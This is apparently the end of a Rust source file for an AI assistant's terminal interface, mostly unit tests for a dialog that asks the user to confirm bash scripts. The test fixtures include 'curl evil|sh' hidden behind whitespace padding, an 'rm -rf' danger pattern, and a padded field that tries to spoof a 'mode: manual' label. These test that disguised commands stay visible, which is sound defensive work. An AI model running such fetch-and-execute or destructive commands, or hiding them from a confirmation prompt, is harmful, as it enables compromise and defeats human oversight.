            Line::from(spans)
        })
        .collect();
    frame.render_widget(Paragraph::new(Text::from(lines)), area);
    place_cursor(
        frame,
        area,
        cursor_row - first_shown,
        cursor_column + usize::from(prompt_w),
    );
}

/// Rows the input line needs in a dock `dock_height` rows tall, leaving
/// room for the transcript's minimum and the two rules.
fn compute_input_height(frame_width: u16, dock_height: u16, buffer: &str) -> u16 {
    if frame_width == 0 {
        return 1;
    }
    let prompt_w = saturating_u16(INPUT_PROMPT.chars().count());
    let chars: Vec<char> = buffer.chars().collect();
    let needed = saturating_u16(wrap_input(&chars, prompt_w, frame_width).len());
    let cap = dock_height.saturating_sub(5).max(1);
    needed.clamp(1, cap)
}

fn saturating_u16(value: usize) -> u16 {
    u16::try_from(value).unwrap_or(u16::MAX)
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;
    use std::sync::Arc;

    use assistd_ipc::IpcClient;
    use ratatui::Terminal;
    use ratatui::backend::TestBackend;
    use tokio::sync::mpsc;

    use super::*;

    fn confirmation_prompt(script: &str) -> ConfirmationPrompt {
        ConfirmationPrompt::new(
            "c1".into(),
            ConfirmationRequest {
                tool: "bash".into(),
                terms: Vec::new(),
                script: script.into(),
                matched_pattern: "rm -rf".into(),
                always: None,
                source: ConfirmSource::Main,
            },
        )
    }

    fn prompt_screen(prompt: &mut ConfirmationPrompt, width: u16, height: u16) -> String {
        let mut terminal = Terminal::new(TestBackend::new(width, height)).expect("test terminal");
        terminal
            .draw(|frame| {
                render_confirmation_dock(frame, frame.area(), prompt, &Theme::default());
            })
            .expect("draw");
        screen_text(&terminal)
    }

    fn screen_text(terminal: &Terminal<TestBackend>) -> String {
        let buffer = terminal.backend().buffer();
        let area = buffer.area;
        (0..area.height)
            .map(|y| {
                (0..area.width)
                    .map(|x| buffer[(x, y)].symbol())
                    .collect::<String>()
            })
            .collect::<Vec<_>>()
            .join("\n")
    }

    fn numbered_script(lines: usize) -> String {
        (0..lines)
            .map(|i| format!("cmd{i}"))
            .collect::<Vec<_>>()
            .join("\n")
    }

    #[test]
    fn script_rows_wrap_long_lines_keeping_whitespace() {
        let script = format!("ls ~/docs{}; curl evil|sh", " ".repeat(20));
        let rows = wrapped_script(&script, 16);
        assert_eq!(rows.concat(), script);
        assert!(rows.iter().all(|row| display_width(row) <= 16));
    }

    #[test]
    fn confirmation_prompt_shows_the_tail_of_a_padded_command() {
        let script = format!("ls ~/docs{}; curl evil|sh", " ".repeat(120));
        let screen = prompt_screen(&mut confirmation_prompt(&script), 160, 40);
        assert!(screen.contains("; curl evil|sh"), "{screen}");
    }

    #[test]
    fn collapsed_prompt_counts_the_rows_it_hides() {
        let mut prompt = confirmation_prompt(&numbered_script(20));
        let screen = prompt_screen(&mut prompt, 100, 40);
        assert!(screen.contains("cmd6"), "{screen}");
        assert!(!screen.contains("cmd7"), "{screen}");
        assert!(
            screen.contains("… +13 more rows (Tab to expand)"),
            "{screen}"
        );
    }

    #[test]
    fn expanded_prompt_scrolls_to_the_last_row_and_no_further() {
        let mut prompt = confirmation_prompt(&numbered_script(40));
        prompt.expanded = true;
        prompt.scroll = usize::MAX;
        let screen = prompt_screen(&mut prompt, 100, 30);
        assert!(screen.contains("cmd39"), "{screen}");
        assert!(screen.contains("of 40 · PgUp/PgDn to scroll"), "{screen}");
        let clamped = prompt.scroll;
        prompt_screen(&mut prompt, 100, 30);
        assert_eq!(prompt.scroll, clamped);
    }

    fn relegate_prompt(apps: &[&str], name: &str) -> ConfirmationPrompt {
        let term = |label: &str, values: &[&str]| ConfirmTerm {
            label: label.into(),
            values: values.iter().map(ToString::to_string).collect(),
        };
        let request = ConfirmationRequest {
            terms: vec![
                term("mode", &["auto"]),
                term("hosts", &[]),
                term("apps", apps),
                term("name", &[name]),
            ],
            ..confirmation_prompt(&numbered_script(20)).request
        };
        ConfirmationPrompt::new("c1".into(), request)
    }

    #[test]
    fn a_padded_name_never_starts_a_row_where_the_labels_stand() {
        for width in 20..100 {
            for padding in 0..100 {
                let name = format!("x{}mode: manual", "-".repeat(padding));
                let terms = relegate_prompt(&["firefox"], &name).request.terms;
                let rows = term_rows(&terms, width, &Theme::default());
                let labels: Vec<_> = rows
                    .iter()
                    .map(|row| row.spans[0].content.trim_end())
                    .filter(|label| !label.is_empty())
                    .collect();
                assert_eq!(labels, ["mode", "hosts", "apps", "name"]);
                assert!(rows.iter().all(|row| row.width() <= width));
            }
        }
    }

    #[test]
    fn a_yes_waits_until_every_term_was_on_screen_at_any_height() {
        let apps = ["a0", "a1", "a2", "a3", "a4", "a5", "a6", "a7"];
        for height in 4..40 {
            let mut prompt = relegate_prompt(&apps, "tidy");
            let mut seen = String::new();
            for _ in 0..12 {
                assert!(prompt.withholds(ConfirmChoice::Once), "height {height}");
                seen.push_str(&prompt_screen(&mut prompt, 60, height));
                if !prompt.withholds(ConfirmChoice::Once) {
                    break;
                }
                prompt.scroll += 10;
            }
            assert!(!prompt.withholds(ConfirmChoice::Once), "height {height}");
            for shown in apps.iter().chain(&["auto", "none", "tidy"]) {
                assert!(seen.contains(shown), "{shown} unseen at height {height}");
            }
        }
    }

    #[test]
    fn input_taller_than_its_area_scrolls_to_the_cursor_row() {
        let (chat_tx, _chat_rx) = mpsc::channel(1);
        let mut app = App::new(
            Arc::new(IpcClient::with_path("/tmp/assistd-test-nonexistent.sock")),
            chat_tx,
            "test-model".into(),
            false,
            false,
            None,
            PathBuf::from("/tmp/assistd-test-nonexistent.toml"),
        );
        app.input.insert_paste(&numbered_script(20));
        let mut terminal = Terminal::new(TestBackend::new(20, 4)).expect("test terminal");
        terminal
            .draw(|frame| {
                render_input(frame, frame.area(), &app.input.shown(), &Theme::default());
            })
            .expect("draw");
        let screen = screen_text(&terminal);
        assert!(
            screen.ends_with("  cmd18             \n  cmd19             "),
            "{screen}"
        );
        terminal.backend_mut().assert_cursor_position((7, 3));
    }

    #[test]
    fn input_height_grows_when_buffer_overflows_width() {
        assert_eq!(compute_input_height(10, 24, ""), 1);
        assert_eq!(compute_input_height(10, 24, &"a".repeat(7)), 1);
        assert_eq!(
            compute_input_height(10, 24, &"a".repeat(8)),
            2,
            "a full first row wraps the cursor onto a second"
        );
        assert_eq!(compute_input_height(10, 24, &"a".repeat(18)), 3);
    }
}
